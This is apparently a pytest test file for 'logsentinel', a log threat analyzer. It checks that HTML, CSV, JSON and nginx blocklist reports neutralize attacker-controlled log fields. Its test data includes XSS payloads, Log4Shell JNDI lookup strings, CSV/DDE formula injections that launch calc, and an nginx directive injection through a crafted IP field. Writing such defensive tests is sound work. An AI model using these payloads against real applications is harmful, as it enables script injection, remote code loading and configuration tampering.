"""输出：HTML 转义、CSV 注入、封禁列表、时间线合并、JSON 结构。"""
import csv
import io
import json
import random
import re
from html.parser import HTMLParser

import pytest

from helpers import line
from logsentinel import i18n
from logsentinel.detectors import Config, analyze
from logsentinel.parser import parse_line, parse_lines
from logsentinel.report import (CSV_COLUMNS, csv_cell, filter_alerts, render_blocklist, render_csv, render_html,
                                render_json, timeline_bars)
from logsentinel.samples import generate

_ALLOWED_TAGS = {"html", "head", "meta", "title", "style", "body", "main", "h1", "h2", "p", "div", "b", "i",
                 "table", "tr", "th", "td", "code", "span"}
_ALLOWED_ATTRS = {"lang", "charset", "http-equiv", "content", "name", "class", "style", "title", "colspan"}


class _Audit(HTMLParser):
    """把报告当成真正的 HTML 解析一遍：只允许出现模板自己的标签和属性。"""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.problems = []

    def handle_starttag(self, tag, attrs):
        if tag not in _ALLOWED_TAGS:
            self.problems.append(f"tag <{tag}>")
        for name, value in attrs:
            if name not in _ALLOWED_ATTRS or name.startswith("on"):
                self.problems.append(f"attr {name} on <{tag}>")
            if value and re.search(r"javascript:|expression\(|url\(", value, re.I):
                self.problems.append(f"value {value!r}")


def audit(html_text):
    parser = _Audit()
    parser.feed(html_text)
    parser.close()
    return parser.problems


_PAYLOADS = ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>', "'><svg/onload=alert(1)>",
             '</td></tr></table><script>alert(1)</script>', '" onmouseover="alert(1)', "</style><script>x</script>",
             "</title><script>x</script>", "<!--", "]]>", "&lt;script&gt;", "<iframe src=javascript:alert(1)>",
             "\"'`<>&", "{{7*7}}", "${jndi:ldap://x/a}", "</code><a href=javascript:alert(1)>x</a>"]


def _crafted_lines():
    """攻击者能控制的每个位置（IP、用户名、时间、请求、状态、Referer、UA、JSON 各字段）都塞入 HTML 载荷。"""
    rows = []
    for p in _PAYLOADS:
        q = p.replace('"', '\\"')
        rows += [
            line(f"/s?q={p}"), line(f"/{p}", status=404), line("/.env", ua=q), line("/.env", referer=q),
            line("/.env", ip=p), line("/.env", ts=p), line("/login", method=p), line(f"/api/login?{p}", method="POST", status=401),
            f'{p} - - [01/Dec/2026:09:00:00 +0000] "GET /.env HTTP/1.1" 404 0',
            f'1.2.3.4 - {p} [01/Dec/2026:09:00:00 +0000] "GET /.env?u={p} HTTP/1.1" 404 0 "-" "x"',
            f'1.2.3.4 - - [01/Dec/2026:09:00:00 +0000] "{q}" 400 0 "-" "-"',
            json.dumps({"remote_addr": p, "ts": 1764579600, "request": "GET /.env HTTP/1.1", "status": 404}),
            json.dumps({"remote_addr": "5.6.7.8", "ts": 1764579600, "method": p, "uri": f"/.env?{p}", "status": 404,
                        "http_user_agent": p, "http_referer": p}),
            json.dumps({"remote_addr": "5.6.7.8", "time": p, "uri": p, "status": 200}),
        ]
    rows += [line("/api/login", method="POST", status=401, ts=f"01/Dec/2026:09:00:{i:02d} +0000") for i in range(10)]
    rows.append(line("/api/login?next=<script>alert(1)</script>", method="POST", status=200, ts="01/Dec/2026:09:00:30 +0000"))
    return rows


@pytest.mark.parametrize("lang", i18n.LANGS)
def test_html_report_never_contains_attacker_markup(lang):
    i18n.set_lang(lang)
    entries = list(parse_lines(_crafted_lines(), source='<script>alert("file")</script>.log'))
    res = analyze(entries)
    assert res.alerts_total > 50 and any(a.rule_id == "BRUTE-002" for a in res.alerts)
    out = render_html(res)
    assert audit(out) == []
    for needle in ("<script", "<img", "<svg", "<iframe", "<a ", "onerror=alert(1)>", "</table><"):
        assert needle not in out.replace("</table><h2>", "").replace("</table>\n", ""), needle
    assert "&lt;script" in out                                            # 载荷以转义后的文本形式出现


def test_html_report_survives_random_garbage():
    rng = random.Random(11)
    alphabet = '<>"\'&/\\=;:(){}$`%+ \tabcxyz019-_.,|#?[]\x1b\x00\u202e中日'
    rows = []
    for _ in range(600):
        junk = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 60)))
        template = rng.choice([
            '{j} - - [01/Dec/2026:09:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "-"',
            '1.2.3.4 - - [01/Dec/2026:09:00:00 +0000] "GET /{j} HTTP/1.1" 404 1 "{j}" "{j}"',
            '1.2.3.4 - {j} [{j}] "{j}" 200 1', '{j}', '{{"remote_addr":"1.2.3.4","ts":1764579600,"uri":"{j}","status":200}}',
            '1.2.3.4 - - [01/Dec/2026:09:00:00 +0000] "POST /login{j} HTTP/1.1" 401 1 "-" "{j}"'])
        rows.append(template.replace("{j}", junk).replace("{{", "{").replace("}}", "}"))
    res = analyze(parse_lines(rows))                                      # 首先：不能抛异常
    out = render_html(res)
    assert audit(out) == []
    json.loads(render_json(res))
    list(csv.reader(io.StringIO(render_csv(res))))
    for row in render_blocklist(res, "medium").splitlines():
        assert re.fullmatch(r"deny [0-9a-f:.]+;  # risk=[\d.]+ [a-z0-9,_-]*", row), row
    for row in render_blocklist(res, "medium", "plain").splitlines():
        assert re.fullmatch(r"[0-9a-f:.]+", row), row


def test_html_basics_for_empty_and_normal_results():
    empty = render_html(analyze([]))
    assert audit(empty) == [] and "Content-Security-Policy" in empty
    for lang, title in (("zh", "威胁分析报告"), ("ja", "脅威分析レポート"), ("en", "Threat Analysis Report")):
        i18n.set_lang(lang)
        out = render_html(analyze(parse_lines(generate())))
        assert title in out and f'<html lang="{lang}">' in out and audit(out) == []
        assert i18n.label("sev", "critical") in out and i18n.label("cat", "sqli") in out


def test_high_risk_card_counts_all_sources_not_just_the_top_20():
    # 回归：卡片数字是从只含前 20 名的列表里数出来的，30 个高危来源显示成 20
    i18n.set_lang("en")
    res = analyze(parse_lines(line("/?x=${jndi:ldap://e/a}", ip=f"10.0.{i}.1") for i in range(30)))
    assert re.search(r"High-risk IPs<b>(\d+)</b>", render_html(res)).group(1) == "30"
    assert res.summary()["high_risk_ips"] == 30 and len(res.summary()["top_offenders"]) == 20


def test_timeline_is_rebucketed_for_long_logs():
    # 回归：每分钟一根柱子，7 天的日志生成 10080 个 div、1.1 MB 的 HTML
    lines = [line("/", ts="%02d/Dec/2026:%02d:%02d:00 +0000" % (d, h, m)) for d in range(1, 8) for h in range(24)
             for m in range(0, 60, 5)]
    res = analyze(parse_lines(lines))
    step, bars = timeline_bars(res)
    assert step == 120 and len(bars) == 84 and sum(r for _, r, _ in bars) == res.total == len(lines)
    out = render_html(res)
    assert out.count('class="bar"') == 84 and len(out) < 40_000
    assert timeline_bars(analyze([])) == (1, [])
    step, bars = timeline_bars(analyze(parse_lines([line("/", ts="01/Jan/1971:00:00:00 +0000"), line("/")])))
    assert len(bars) <= 121 and sum(r for _, r, _ in bars) == 2


def test_alert_details_are_capped_with_a_notice():
    i18n.set_lang("en")
    lines = [line("/.env", status=404, ip=f"10.0.{i // 200}.{i % 200}") for i in range(700)]
    out = render_html(analyze(parse_lines(lines)))
    assert out.count("<td>PROBE-001</td>") == 500 and "first 500 of 700" in out


# ---------------------------------------------------------------- CSV

@pytest.mark.parametrize("value", ["=1+1", "+1", "-1 union select", "@SUM(A1)", "\t=1", "\r=1", "  =HYPERLINK(\"x\")",
                                   "=cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0"])
def test_csv_cell_neutralizes_formulas(value):
    assert csv_cell(value).startswith("'")


def test_csv_cell_leaves_ordinary_text_alone():
    for value in ["", "abc", "1.2.3.4", "2001:db8::1", "2026-12-01T09:00:00+00:00", "SQLI-001", "a=b", "x-y"]:
        assert csv_cell(value) == value


def test_csv_export_is_valid_and_injection_safe():
    lines = [line("/p?id=-1%20UNION%20SELECT%201,2"),                    # 证据以 union 开头
             line("/p?id=%27%20or%201=1"),
             line("/s?q=%3Cscript%3E=cmd|%27/C%20calc%27!A0"),
             line('/.env?x=a,b;"c"\r\nd', status=404),
             line("/x", ua="=nikto"),
             line("/q?a=;echo%20-n%20x")]
    rs_file = {"rules": [{"id": "T-1", "name": "=1+1", "pattern": r"[=+@-][^&]{1,40}", "category": "test"}]}
    from logsentinel.rules import build_ruleset
    res = analyze(parse_lines(lines, source="=evil.log"), ruleset=build_ruleset(rs_file))
    text = render_csv(res)
    rows = list(csv.reader(io.StringIO(text)))
    assert tuple(rows[0]) == CSV_COLUMNS and len(rows) == res.alerts_total + 1 > 6
    for row in rows[1:]:
        assert len(row) == len(CSV_COLUMNS)
        for cell in row:
            assert not cell.lstrip(" \t\r\n").startswith(("=", "+", "-", "@")), row
    names = {r[3] for r in rows[1:]}
    assert "'=1+1" in names
    assert all(r[9] == "'=evil.log" for r in rows[1:])
    assert rows[1][0].startswith("2026-12-01T09:00:00")


def test_min_severity_filters_details_only():
    res = analyze(parse_lines(generate()))
    high = filter_alerts(res, "high")
    assert 0 < len(high) < len(res.alerts) and {a.severity for a in high} <= {"high", "critical"}
    assert filter_alerts(res, "low") is res.alerts
    doc = json.loads(render_json(res, "critical"))
    assert doc["min_severity"] == "critical" and {a["severity"] for a in doc["alerts"]} == {"critical"}
    assert doc["summary"]["alerts_total"] == res.alerts_total           # 汇总与评分不受影响
    assert len(render_csv(res, "critical").splitlines()) == len(doc["alerts"]) + 1


def test_json_structure():
    doc = json.loads(render_json(analyze(parse_lines(generate()))))
    assert doc["tool"] == "logsentinel" and doc["version"] and doc["language"] == "zh"
    s = doc["summary"]
    assert s["total_requests"] == 962 and s["unique_ips"] == 66 and s["alerts_total"] == len(doc["alerts"])
    assert s["time_range"][0] < s["time_range"][1]
    assert set(doc["alerts"][0]) == {"kind", "rule_id", "name", "category", "severity", "ip", "time", "evidence",
                                     "line_no", "count", "source"}
    assert [o["risk"] for o in s["top_offenders"]] == sorted((o["risk"] for o in s["top_offenders"]), reverse=True)
    assert json.loads(render_json(analyze([])))["summary"]["time_range"] == [None, None]


# ---------------------------------------------------------------- 封禁列表

def test_blocklist_formats_levels_and_safety():
    res = analyze(parse_lines(generate()))
    nginx = render_blocklist(res).splitlines()
    plain = render_blocklist(res, fmt="plain").splitlines()
    assert len(nginx) == len(plain) == 5 and nginx[0].startswith("deny 203.0.113.30;  # risk=")
    assert plain == [row.split()[1].rstrip(";") for row in nginx]
    assert "203.0.113.60" not in plain and all(ip.startswith("203.0.113.") for ip in plain)
    assert len(render_blocklist(res, "critical", "plain").splitlines()) == 2
    assert "203.0.113.60" not in render_blocklist(res, "medium", "plain")     # 该来源只是 low
    assert render_blocklist(analyze([])) == ""


def test_blocklist_never_contains_loopback_hostnames_or_allowlisted_sources():
    attack = "/?x=${jndi:ldap://e/a}"
    lines = [line(attack, ip=ip) for ip in ("127.0.0.1", "::1", "crawler.example.net", "2001:DB8::7", "198.51.100.9", "10.0.0.5")]
    from logsentinel.detectors import parse_networks
    res = analyze(parse_lines(lines), Config(allow=parse_networks(["10.0.0.0/8"])))
    assert render_blocklist(res, fmt="plain").splitlines() == ["198.51.100.9", "2001:db8::7"]


def test_crafted_ip_field_cannot_inject_nginx_directives():
    # 回归：IP 字段原样写入 "deny {ip};"，伪造日志行即可往封禁配置里注入任意指令
    crafted = '1.1.1.1;}include/etc/passwd; - - [01/Dec/2026:09:00:00 +0000] "GET /?x=${jndi:ldap://e/a} HTTP/1.1" 200 5'
    assert parse_line(crafted) is None
    assert render_blocklist(analyze(parse_lines([crafted]))) == ""
